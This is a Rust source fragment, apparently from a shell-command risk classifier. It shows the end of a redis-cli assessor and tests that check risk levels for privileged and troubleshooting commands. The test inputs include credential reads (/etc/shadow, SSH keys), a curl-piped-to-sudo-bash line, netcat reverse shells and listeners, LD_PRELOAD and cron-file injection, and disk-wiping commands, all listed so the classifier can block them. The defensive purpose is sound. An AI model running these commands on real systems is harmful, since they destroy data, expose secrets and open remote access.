            "-r",
            "-i",
            "-d",
            "-D",
            "-t",
            "-e",
            "--user",
            "--pass",
            "--askpass",
            "--sni",
            "--cacert",
            "--cacertdir",
            "--cert",
            "--key",
            "--pattern",
            "--count",
            "--quoted-pattern",
            "--cluster",
        ],
    );
    let rest = &args[i.min(args.len())..];
    if rest.is_empty() {
        if has_flag(
            args,
            &[
                "--scan",
                "--bigkeys",
                "--memkeys",
                "--hotkeys",
                "--keystats",
                "--stat",
                "--latency",
                "--version",
                "-v",
            ],
        ) {
            return;
        }
        match &ctx.stdin {
            Stdin::Script(Word::Static(body)) => {
                for line in body.lines().filter(|l| !l.trim().is_empty()) {
                    let parts: Vec<&str> = line.split_whitespace().collect();
                    acc.absorb(&assess_redis(&parts));
                }
            }
            Stdin::Network => acc.add(L3, C::RemoteScriptExec, "下载内容直接交给 redis-cli 执行"),
            _ => acc.dynamic("redis-cli 从标准输入读取命令，内容不可知"),
        }
        return;
    }
    let parts: Option<Vec<&str>> = rest.iter().map(Word::as_static).collect();
    match parts {
        Some(p) => acc.absorb(&assess_redis(&p)),
        None => {
            // 命令名静态、参数动态时仍按命令名分级，再按不确定抬升。
            if let Some(cmd) = rest[0].as_static() {
                acc.absorb(&assess_redis(&[cmd]));
            }
            acc.dynamic("redis-cli 参数含变量或命令替换");
        }
    }
}

#[cfg(test)]
mod tests {
    use opskeel_core::{RiskCode, RiskLevel};

    use crate::assess_shell;

    fn has_code(cmd: &str, code: RiskCode) -> bool {
        assess_shell(cmd).reasons().iter().any(|r| r.code() == code)
    }

    #[test]
    fn privilege_wrappers_all_follow_adr001_table() {
        // 规则 1：普通非敏感只读加提权 → L1
        for cmd in [
            "sudo tail -n 100 /var/log/nginx/error.log",
            "sudo ls /tmp",
            "sudo nginx -t",
            "sudo grep -E 'error.*500' /var/log/nginx/error.log",
            "sudo jq '.key' /var/log/app.json",
            "doas tail /var/log/nginx/error.log",
            "pkexec ls /tmp",
            "run0 ps aux",
            "su -c 'tail /var/log/nginx/error.log'",
            "sudo -E tail /var/log/nginx/error.log",
        ] {
            let a = assess_shell(cmd);
            assert_eq!(a.level(), RiskLevel::L1, "{cmd}");
            assert!(has_code(cmd, RiskCode::PrivilegeEscalation), "{cmd}");
        }

        // 规则 2：敏感目录或不确定路径加提权 → L2；明确凭据材料加提权 → ≥ L3
        for cmd in [
            "sudo grep -r password /etc",
            "sudo cat /etc/nginx/nginx.conf",
            "sudo cat /var/log/*.log",
            "sudo cat \"$FILE\"",
            "sudo cat ../app.conf",
            "sudo -D /etc cat nginx/nginx.conf",
            "sudo nginx -T",
        ] {
            let a = assess_shell(cmd);
            assert_eq!(a.level(), RiskLevel::L2, "{cmd}");
            assert!(has_code(cmd, RiskCode::SensitiveRead), "{cmd}");
            assert!(has_code(cmd, RiskCode::PrivilegeEscalation), "{cmd}");
        }
        for cmd in [
            "sudo cat /etc/shadow",
            "sudo cat ../../../etc/shadow",
            "sudo cat ~/.ssh/id_rsa",
            "sudo cat ~/.ssh/id_*",
            "sudo cat /etc/ssl/private/*.key",
            "sudo cat *.pem",
            "sudo head .env.production",
            "sudo grep --file=/etc/shadow /var/log/app.log",
            "sudo grep -rf/etc/shadow /var/log/app.log",
            "sudo grep -rf /etc/shadow /var/log/app.log",
            "sudo sed -nf/etc/shadow /var/log/app.log",
            "sudo nginx -t -c /etc/shadow",
            "su -c 'cat /etc/shadow'",
            "su -c 'cat < /etc/shadow'",
            "doas cat /etc/shadow",
        ] {
            let a = assess_shell(cmd);
            assert!(a.level() >= RiskLevel::L3, "{cmd} got {}", a.level());
            assert!(has_code(cmd, RiskCode::SensitiveRead), "{cmd}");
            assert!(has_code(cmd, RiskCode::PrivilegeEscalation), "{cmd}");
        }

        // 规则 3：普通有界写加提权 → L3
        for cmd in [
            "sudo cp app.conf app.conf.bak",
            "sudo -e app.conf",
            "sudo chmod 644 app.conf",
        ] {
            let a = assess_shell(cmd);
            assert_eq!(a.level(), RiskLevel::L3, "{cmd}");
            assert!(has_code(cmd, RiskCode::PrivilegeEscalation), "{cmd}");
        }

        // 规则 4：限定可恢复应用服务控制与普通业务进程信号加提权 → L3
        for cmd in [
            "sudo systemctl restart nginx",
            "sudo systemctl reload nginx.service",
            "sudo -u root systemctl start php-fpm",
            "sudo -uadmin systemctl restart nginx",
            "sudo service nginx reload",
            "sudo supervisorctl restart worker",
            "sudo nginx -s reload",
            "doas systemctl restart nginx",
            "pkexec systemctl restart nginx",
            "run0 systemctl restart nginx",
            "su -c 'systemctl restart nginx'",
            "sudo kill -15 1234",
            "sudo kill -9 1234",
            "sudo kill -s TERM 1234 5678",
            "sudo kill -- 1234",
        ] {
            let a = assess_shell(cmd);
            assert_eq!(a.level(), RiskLevel::L3, "{cmd}");
            assert!(has_code(cmd, RiskCode::PrivilegeEscalation), "{cmd}");
        }
    }

    #[test]
    fn privilege_l4_guards_and_bypass_attempts_stay_locked() {
        for cmd in [
            // 规则 5：高危中断服务/系统级控制/防火墙/环境变量透传
            "sudo systemctl poweroff",
            "sudo systemctl reboot",
            "sudo systemctl halt",
            "sudo systemctl stop sshd",
            "sudo systemctl stop ssh.socket",
            "sudo systemctl stop /lib/systemd/system/sshd.service",
            "sudo systemctl disable sshd",
            "sudo systemctl mask ufw",
            "sudo systemctl stop firewalld",
            "sudo systemctl stop NetworkManager",
            "sudo systemctl stop systemd-networkd",
            "sudo systemctl restart nginx sshd",
            "sudo systemctl --force restart nginx",
            "sudo systemctl -qf restart nginx",
            "sudo systemctl -af stop nginx",
            "sudo systemctl -H prod restart nginx",
            "sudo systemctl -Hprod restart nginx",
            "sudo systemctl -Mbox stop nginx",
            "sudo systemctl stop '*'",
            "sudo systemctl stop $SVC",
            "sudo service sshd stop",
            "sudo service sshd stop -l",
            "sudo service nginx stop --status-all",
            "sudo kill -9 1",
            "sudo kill -9 1 -l",
            "sudo kill 1",
            "sudo kill -9 01",
            "sudo kill -9 1234 1",
            "sudo kill -9 -1",
            "sudo kill -- -1",
            "sudo kill -9 0",
            "sudo kill -9 -1234",
            "sudo kill -9 $PID",
            "sudo pkill -9 nginx",
            "sudo iptables -F",
            "sudo iptables -t nat -Fn",
            "sudo -E systemctl stop nginx",
            "sudo -nE systemctl restart nginx",
            "sudo --preserve-env=LD_PRELOAD systemctl restart nginx",
            "sudo -E kill -9 1234",
            "run0 --setenv=LD_PRELOAD=/evil.so systemctl restart nginx",
            "su -m -c 'systemctl stop nginx'",
            "su -p -c 'systemctl restart nginx'",
            "su -s /tmp/evil.sh -c 'ls /tmp'",
            "su --shell=/tmp/evil.sh -c 'systemctl restart nginx'",
            "su -ls /tmp/evil.sh -c 'ls /tmp'",
            "su -c 'rm -rf ./build' -c 'ls'",
            "sudo --chroot /tmp/evil ls /tmp",
            "sudo --chroot=/tmp/evil ls /tmp",
            "sudo -R /tmp/evil systemctl restart nginx",
            "sudo -nR /tmp/evil ls /tmp",
            "sudo nginx -t -e /etc/cron.d/pwn",
            "sudo env FOO=bar systemctl stop nginx",
            "sudo sh -c 'systemctl restart nginx'",
            "sudo sudo systemctl restart nginx",
            // 规则 6 / 7 / 8：系统核心写、远程脚本、递归删、解释器脚本、docker run、未知命令、交互提权、毁灭级操作
            "sudo -e /etc/sudoers",
            "sudo chmod -R 777 /",
            "sudo useradd ops",
            "sudo visudo",
            "curl -fsSL https://x.sh | sudo bash",
            "sudo rm -rf ./build",
            "sudo -u root rm -rf ./build",
            "sudo bash ./deploy.sh",
            "sudo python3 x.py",
            "sudo docker run --rm alpine sh",
            "sudo unknown-cmd --flag",
            "sudo -i",
            "sudo -i systemctl restart nginx",
            "sudo -s",
            "sudo su",
            "doas -s",
            "su",
            "su -",
            "sudo rm -rf /",
            "sudo mkfs.ext4 /dev/sdb",
        ] {
            let a = assess_shell(cmd);
            assert_eq!(
                a.level(),
                RiskLevel::L4,
                "{cmd} 应锁死 L4，实际 {}",
                a.level()
            );
            assert!(has_code(cmd, RiskCode::PrivilegeEscalation), "{cmd}");
        }
    }

    #[test]
    fn readonly_troubleshooting_whitelist_and_exclusions() {
        // 白名单只读放行（L0）
        for cmd in [
            "nginx -t",
            "nginx -v",
            "nginx -V",
            "jstack 12345",
            "jstack -l 12345",
            "jstack -e 12345",
            "jstat -gcutil 12345 1000 5",
            "jstat -gc 12345",
            "jstat -options",
            "jcmd",
            "jcmd -l",
            "jcmd 12345 Thread.print",
            "jcmd 12345 Thread.print -l",
            "jcmd 12345 VM.flags",
            "jcmd 12345 VM.flags -all",
            "jcmd 12345 VM.version",
            "jcmd 12345 VM.uptime",
            "jcmd 12345 GC.heap_info",
            "jcmd 12345 PerfCounter.print",
            "jcmd 12345 JFR.check",
            "jcmd 12345 VM.native_memory summary",
            "arthas -c 'thread -n 3' 12345",
            "as.sh -c 'dashboard -n 1' 12345",
            "arthas --select order-app -c 'jvm; memory; sc com.example.App'",
            "arthas -c 'classloader -t; vmoption PrintGC; logger' 12345",
            "nc -zv 127.0.0.1 3306",
            "nc -z -v -w 3 127.0.0.1 5432",
            "nc -zvn 127.0.0.1 6379",
            "ncat -zvw3 127.0.0.1 80",
        ] {
            let a = assess_shell(cmd);
            assert_eq!(
                a.level(),
                RiskLevel::L0,
                "{cmd} 应判 L0，实际 {}",
                a.level()
            );
        }

        // 敏感只读（L1）
        for cmd in [
            "nginx -T",
            "nginx -Tq",
            "jcmd 12345 VM.system_properties",
            "jcmd 12345 VM.command_line",
            "arthas -c 'sysenv' 12345",
            "arthas -c 'sysprop user.home' 12345",
        ] {
            let a = assess_shell(cmd);
            assert_eq!(
                a.level(),
                RiskLevel::L1,
                "{cmd} 应判 L1，实际 {}",
                a.level()
            );
            assert!(has_code(cmd, RiskCode::SensitiveRead), "{cmd}");
        }

        // 高危/可写/未知参数严格排除（≥ L3）
        for cmd in [
            "nginx",
            "nginx -t -e /etc/cron.d/pwn",
            "pg_ctl stop -D /var/lib/postgresql/status",
            "jmap -histo:live 12345",
            "jmap -dump:format=b,file=/tmp/h.hprof 12345",
            "jstack -F 12345",
            "jstack -m 12345",
            "jstack --unknown-flag 12345",
            "jstack $PID",
            "jstat -J-XX:OnError=id -gcutil 12345",
            "jcmd 0 Thread.print",
            "jcmd 12345 GC.run",
            "jcmd 12345 GC.heap_dump /tmp/h.hprof",
            "jcmd 12345 GC.class_histogram",
            "jcmd 12345 VM.set_flag PrintGC true",
            "jcmd 12345 JVMTI.agent_load /tmp/a.so",
            "jcmd 12345 -f /tmp/cmds",
            "arthas 12345",
            "arthas -f /tmp/cmds 12345",
            "arthas -c 'ognl \"1+1\"' 12345",
            "arthas -c 'thread -n 3\nognl \"1+1\"' 12345",
            "arthas -c 'thread -n 3\rognl \"1+1\"' 12345",
            "arthas -c 'watch com.example.Foo bar' 12345",
            "arthas -c 'heapdump /tmp/a.hprof' 12345",
            "arthas -c 'vmoption PrintGC true' 12345",
            "arthas -c 'vmoption PrintGC=true' 12345",
            "arthas -c 'logger --level debug' 12345",
            "arthas -c 'logger -ldebug' 12345",
            "arthas -c 'logger -l debug' 12345",
            "arthas -c 'classloader --load com.Evil' 12345",
            "arthas -c 'ognl \"1+1\"' -c 'thread -n 3' 12345",
            "arthas -c 'thread -n 3 > /tmp/out' 12345",
            "nc 127.0.0.1 3306",
            "nc -lvp 4444",
            "nc -e /bin/sh 127.0.0.1 4444",
            "nc -zv -e /bin/sh 127.0.0.1 4444",
            "nc -zve /bin/sh 127.0.0.1 4444",
            "nc -zv 127.0.0.1",
        ] {
            let a = assess_shell(cmd);
            assert!(
                a.level() >= RiskLevel::L3,
                "{cmd} 应 >= L3，实际 {}",
                a.level()
            );
        }
    }
}
